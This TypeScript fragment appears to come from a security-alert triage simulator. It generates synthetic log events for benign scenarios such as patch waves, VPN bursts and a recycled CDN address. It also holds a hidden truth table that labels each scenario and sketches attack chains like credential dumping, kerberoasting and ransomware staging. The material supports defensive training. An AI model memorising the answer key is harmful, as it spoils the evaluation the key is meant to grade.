          { user: u, src_ip: intIp(rng, es), domain: 'login.' + es.domain, auth_result: 'failure' }),
      ],
      entities: { users: [u], hosts: [], ips: [], domains: [dom] },}
  },
}

// T2. Recycled benign infra (stale IOC now CDN edge)
const b_recycled_cdn: SynthFamily = {
  id: 'flagged-ip-now-cdn', band: 'L2',
  label: 'Historically flagged address now serving CDN content for sanctioned app',
  make: (rng, es, anchor) => {
    const staleIp = extIp(rng)
    const u = pick(rng, es.identities)
    return {
      events: [
        ev(rng, anchor, 'web', 'Proxy:Web', 'web', 'http-get', 'success',
          { user: u, src_ip: intIp(rng, es), domain: 'js.cdn-vendor.example.net', url: `https://${staleIp}/lib.js` }),
        ev(rng, anchor + 5000, 'web', 'Intel:Sighting', 'web', 'intel-lookup', 'unknown',
          { domain: 'js.cdn-vendor.example.net', src_ip: staleIp,
            mail_oauth: 'intel: flagged 2025-04 (phishing kit); current rDNS: cdn-vendor edge; AV 0/90; domain age 14 months' }),
        ev(rng, anchor + 10_000, 'web', 'Proxy:Web', 'web', 'http-get', 'success',
          { user: pick(rng, es.identities), src_ip: intIp(rng, es), domain: 'js.cdn-vendor.example.net', url: `https://${staleIp}/lib.js` }),
      ],
      entities: { users: [u], hosts: [], ips: [staleIp], domains: ['js.cdn-vendor.example.net'] },}
  },
}

// ---- B9-B12: benign baseline filler (corporate noise) ----
const b_vpn_burst: SynthFamily = {
  id: 'vpn-login-burst-branch', band: 'L1',
  label: 'VPN logon burst from branch office range during morning window',
  make: (rng, es, anchor) => {
    const events: NormalizedEvent[] = []
    const branch = `${es.subnet}77.${rr(rng, 2, 254)}`
    for (let i = 0; i < rr(rng, 12, 30); i++) {
      const u = pick(rng, es.identities)
      events.push(ev(rng, anchor + i * 30_000, 'identity', 'VPN:Logon', 'identity', 'vpn-logon', 'success',
        { user: u, src_ip: branch, domain: 'vpn.' + es.domain, auth_result: 'mfa_satisfied' }))
    }
    return { events, entities: { users: [], hosts: [], ips: [branch], domains: [] } }
  },
}

const b_patch_wave: SynthFamily = {
  id: 'patch-wave-installs', band: 'L1',
  label: 'Software-update install burst across fleet in maintenance window',
  make: (rng, es, anchor) => {
    const events: NormalizedEvent[] = []
    for (let i = 0; i < rr(rng, 10, 25); i++) {
      const host = pick(rng, [...es.workstations, ...es.servers])
      events.push(ev(rng, anchor + i * 20_000, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
        { host, user: 'SYSTEM', process: 'msiexec.exe', parent_process: 'TiWorker.exe',
          cmd_line: `msiexec.exe /i update-${rr(rng, 100, 999)}.msi /quiet` }))
    }
    return { events, entities: { users: [], hosts: [], ips: [], domains: [] } }
  },
}

const b_mail_forward_spf: SynthFamily = {
  id: 'mail-forward-spf-mismatch', band: 'L2',
  label: 'Mail delivery with SPF softfail from legitimate forwarding service',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    return {
      events: [
        ev(rng, anchor, 'email', 'M365:Delivery', 'email', 'mail-delivery', 'success',
          { user: u, domain: 'gw.forwarding-vendor.example.net',
            mail_oauth: 'SPF softfail (forwarded); DKIM pass; DMARC pass' }),
        ev(rng, anchor + 60_000, 'email', 'M365:Delivery', 'email', 'mail-delivery', 'success',
          { user: pick(rng, es.admins), domain: 'gw.forwarding-vendor.example.net',
            mail_oauth: 'SPF softfail (forwarded); DKIM pass' }),
      ],
      entities: { users: [u], hosts: [], ips: [], domains: ['gw.forwarding-vendor.example.net'] },
    }
  },
}

const b_admin_2fa_reset: SynthFamily = {
  id: 'mfa-reset-ticketed', band: 'L2',
  label: 'MFA method reset for user with matching helpdesk ticket and callback verification',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const tk = `SD-${rr(rng, 20000, 29999)}`
    return {
      events: [
        ev(rng, anchor - 1_800_000, 'admin', 'ServiceDesk:Ticket', 'admin', 'ticket-create', 'success',
          { user: u, domain: `${tk}: lost phone; callback to manager verified; agent ${pick(rng, es.admins)}` }),
        ev(rng, anchor, 'admin', 'EntraID:Audit', 'admin', 'mfa-method-change', 'success',
          { user: u, cloud_account: 'entra', mail_oauth: `reset per ${tk}; manager callback logged` }),
      ],
      entities: { users: [u], hosts: [], ips: [], domains: [] },}
  },
}

// ============================================================
// Registry — 24 families
// ============================================================

export const SYNTH_FAMILIES: SynthFamily[] = [
  m_infostealer_saas, b_traveling_exec,
  m_helpdesk_rmm, b_ticketed_rmm,
  m_device_code_phish, b_sanctioned_app,
  m_nhi_leaked_pat, b_terraform_iam,
  m_shadow_ai_exfil, b_sanctioned_sync,
  m_aitm_replay, m_password_spray, b_authed_scanner,
  m_lsass_access, m_lolbin_encoded, b_sccm_patch,
  m_kerberoast, m_lateral_smb, m_ransomware_staging,
  m_silent_source, b_maintenance_gap,
  m_clean_infra, b_recycled_cdn,
  b_vpn_burst, b_patch_wave, b_mail_forward_spf, b_admin_2fa_reset,
]

/** Family id -> truth binding. Malicious families carry the truth
 *  chain (what actually happened, server-only); benign families
 *  carry the benign cause. This is the ONLY truth table. */
export const FAMILY_TRUTH: Record<string, { label: TruthLabel; chain: string[]; cause?: string }> = {
  'saas-login-new-ip': { label: 'TP', chain: ['infostealer ran on endpoint', 'credentials harvested', 'SaaS login from residential proxy', 'bulk mail read'] },
  'saas-login-travel-ip': { label: 'BTP', chain: [], cause: 'approved travel with corporate VPN/Private Relay egress' },
  'rmm-install-new-host': { label: 'TP', chain: ['helpdesk social engineering', 'credential reset by attacker-influenced flow', 'signed RMM installed', 'full-control session'] },
  'rmm-install-ticketed': { label: 'BTP', chain: [], cause: 'ticketed remote support session with approver' },
  'oauth-consent-new-app': { label: 'TP', chain: ['device-code phishing mail', 'consent granted to unverified app', 'Mail.Read/Files.Read.All abused'] },
  'oauth-consent-sanctioned': { label: 'BTP', chain: [], cause: 'change-ticketed verified-publisher app rollout' },
  'pat-use-new-scope': { label: 'TP', chain: ['leaked PAT used from new network', 'workflow modified to dump secrets', 'secrets read'] },
  'pat-use-terraform': { label: 'BTP', chain: [], cause: 'terraform IAM release under change ticket' },
  'upload-new-cloud-domain': { label: 'TP', chain: ['bulk upload to personal cloud', 'shadow-AI prompt with corporate material'] },
  'upload-sanctioned-sync': { label: 'BTP', chain: [], cause: 'sanctioned corporate file sync within baseline' },
  'session-token-replay': { label: 'TP', chain: ['AiTM portal phish', 'session cookie replay from new ASN', 'MFA method added by attacker'] },
  'logon-failure-burst-then-success': { label: 'TP', chain: ['password spray across identities', 'one success + MFA satisfied'] },
  'logon-failure-burst-scanner': { label: 'BTP', chain: [], cause: 'authorized auth scanner under change ticket' },
  'lsass-access-by-new-tool': { label: 'TP', chain: ['rundll32 injected', 'lsass credential dump', 'output staged to share'] },
  'encoded-command-download': { label: 'TP', chain: ['encoded download cradle', 'payload fetched from C2', 'stage2 written'] },
  'encoded-command-sccm': { label: 'BTP', chain: [], cause: 'SCCM Patch Tuesday maintenance script' },
  'kerberos-request-volume-anomaly': { label: 'TP', chain: ['RC4 TGS harvesting against service accounts', 'offline cracking staged'] },
  'remote-service-create-host-pair': { label: 'TP', chain: ['SMB admin-share write', 'remote service create', 'C2 beacon'] },
  'mass-file-rename-and-exfil': { label: 'TP', chain: ['mass encryption writes', 'shadow copies deleted', 'archive exfiltrated'] },
  'edr-agent-telemetry-gap': { label: 'TP', chain: ['defender reconfigured', 'telemetry gap during staging', 'unknown binary on resume'] },
  'edr-agent-maintenance-gap': { label: 'BTP', chain: [], cause: 'ticketed firmware maintenance reboot' },
  'new-domain-mail-link': { label: 'TP', chain: ['finance-themed phish from fresh domain', 'portal credential capture attempted'] },
  'flagged-ip-now-cdn': { label: 'BTP', chain: [], cause: 'recycled infra: old flagged IP now CDN edge for sanctioned vendor' },
  'vpn-login-burst-branch': { label: 'BTP', chain: [], cause: 'branch-office morning VPN logon wave' },
  'patch-wave-installs': { label: 'BTP', chain: [], cause: 'fleet patch wave in maintenance window' },
  'mail-forward-spf-mismatch': { label: 'BTP', chain: [], cause: 'legitimate forwarding service SPF softfail' },
  'mfa-reset-ticketed': { label: 'BTP', chain: [], cause: 'ticketed MFA reset with manager callback' },
}

/** Neutral display label for a family (never verdict-bearing). */
export const familyLabel = (id: string): string =>
  SYNTH_FAMILIES.find((f) => f.id === id)?.label ?? id

/** Compute a synthesis: fixed-seed reproducible for (family, seed). */
export function synthesize(familyId: string, seed: number, estateKey: string, anchorMs: number): ChainSynthesis | null {
  const fam = SYNTH_FAMILIES.find((f) => f.id === familyId)
  if (!fam) return null
  const es = estateKey ? ESTATES.find((x) => x.key === estateKey) ?? ESTATES[0]! : ESTATES[0]!
  const rng = mulberry32(seed)
  const { events, entities } = fam.make(rng, es, anchorMs)
  const truth = FAMILY_TRUTH[familyId] ?? { label: 'FP' as TruthLabel, chain: [], cause: 'unmapped family (honest fallback)' }
  events.sort((a, b) => a.event_ts.localeCompare(b.event_ts))
  return { family: familyId, estate: es.key, events, truth, band: fam.band, entities }
}
